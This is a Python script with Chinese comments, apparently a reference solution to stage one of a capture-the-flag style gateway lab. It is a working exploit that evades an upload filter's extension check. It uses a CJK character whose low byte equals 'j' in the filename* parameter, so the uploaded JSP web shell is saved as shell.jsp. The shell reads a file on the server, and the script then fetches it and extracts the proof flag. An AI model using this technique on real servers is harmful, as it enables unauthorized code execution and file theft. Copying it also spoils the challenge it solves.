#!/usr/bin/env python3
"""Stage 1 参考实现：multipart 上传并读取 stage1 proof。

脚本默认参数对应常见三阶段网关布局，可直接运行；实际入口、字段名、
保存路径和 proof 位置以侦察结果为准，通过命令行参数覆盖。
"""

from __future__ import annotations

import argparse
import http.client
import json
import re
import sys
from urllib.parse import urlsplit


def low_byte_char(target: str) -> str:
    """返回一个字符，使其低 8 位等于 target 的低 8 位。

    保存端按字符低 8 位写字节时，ord(ch) & 0xFF 才是最终落盘字节。
    默认在 CJK 统一表意文字区段取第一个满足条件的字符；
    如果目标环境过滤了该字符，换一个区段或换搜索方向即可。
    """
    code = ord(target) & 0xFF
    for cp in range(0x4E00, 0x9FFF + 1):
        if (cp & 0xFF) == code:
            return chr(cp)
    raise ValueError(f"找不到低字节为 0x{code:02x} 的字符")


def build_multipart(field: str, filename_star: str, content: bytes, boundary: str) -> bytes:
    head = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename*={filename_star}\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode("utf-8")
    tail = f"\r\n--{boundary}--\r\n".encode("utf-8")
    return head + content + tail


def main() -> int:
    parser = argparse.ArgumentParser(description="Stage 1 参考实现：multipart 上传")
    parser.add_argument("--base", default="http://127.0.0.1:48080", help="目标根地址")
    parser.add_argument("--upload-path", default="/stage1/upload.jsp", help="上传接口")
    parser.add_argument("--saved-path", default="/stage1/uploads/shell.jsp", help="保存后的访问路径")
    parser.add_argument("--proof-path", default="/opt/ghost/stage1.proof", help="stage1 proof 路径")
    parser.add_argument("--field", default="file", help="multipart 字段名")
    parser.add_argument("--shell-name", default="shell", help="保存文件的主名")
    parser.add_argument("--dry-run", action="store_true", help="只打印请求结构，不发送")
    args = parser.parse_args()

    parts = urlsplit(args.base)
    host = parts.hostname
    if not host:
        print(json.dumps({"stage": 1, "ok": False, "error": "base 缺少主机名"}, ensure_ascii=False))
        return 2
    port = parts.port or (443 if parts.scheme == "https" else 80)

    tricky = low_byte_char("j")
    filename_star = f"UTF-8''{args.shell_name}.{tricky}sp"
    jsp = (
        '<%@ page import="java.nio.file.Files,java.nio.file.Path" %>'
        f'<%= Files.readString(Path.of("{args.proof_path}")).trim() %>'
    ).encode("utf-8")

    boundary = "----guided-stage1"
    body = build_multipart(args.field, filename_star, jsp, boundary)
    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "Content-Length": str(len(body)),
    }

    if args.dry_run:
        print(json.dumps({
            "stage": 1,
            "dry_run": True,
            "url": f"{args.base}{args.upload_path}",
            "filename_star": filename_star,
            "expected_saved_name": f"{args.shell_name}.jsp",
            "saved_path": args.saved_path,
            "body_preview": body.decode("utf-8", "replace")[:1200],
        }, ensure_ascii=False, indent=2))
        return 0

    try:
        conn = http.client.HTTPConnection(host, port, timeout=15)
        conn.request("POST", args.upload_path, body=body, headers=headers)
        response = conn.getresponse()
        upload_body = response.read().decode("utf-8", "replace")
        upload_status = response.status
        conn.close()
    except Exception as exc:  # noqa: BLE001
        print(json.dumps({"stage": 1, "ok": False, "error": f"上传失败：{exc}"}, ensure_ascii=False))
        return 1

    result = {
        "stage": 1,
        "upload_status": upload_status,
        "upload_body": upload_body[:2000],
        "saved_path": args.saved_path,
    }

    try:
        conn = http.client.HTTPConnection(host, port, timeout=15)
        conn.request("GET", args.saved_path)
        response = conn.getresponse()
        saved_body = response.read().decode("utf-8", "replace")
        result["saved_status"] = response.status
        result["saved_body"] = saved_body[:2000]
        conn.close()
    except Exception as exc:  # noqa: BLE001
        result["saved_error"] = str(exc)
        saved_body = ""

    match = re.search(r"[A-Za-z0-9_]+_stage_1\{[^}\r\n]+\}", saved_body)
    if not match:
        match = re.search(r"[A-Za-z0-9_]+_stage_1\{[^}\r\n]+\}", upload_body)
    if match:
        result["ok"] = True
        result["proof"] = match.group(0)
    else:
        result["ok"] = False
        result["hint"] = "未在响应中找到 stage1 proof；检查保存路径、proof 路径或上传字段名"

    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
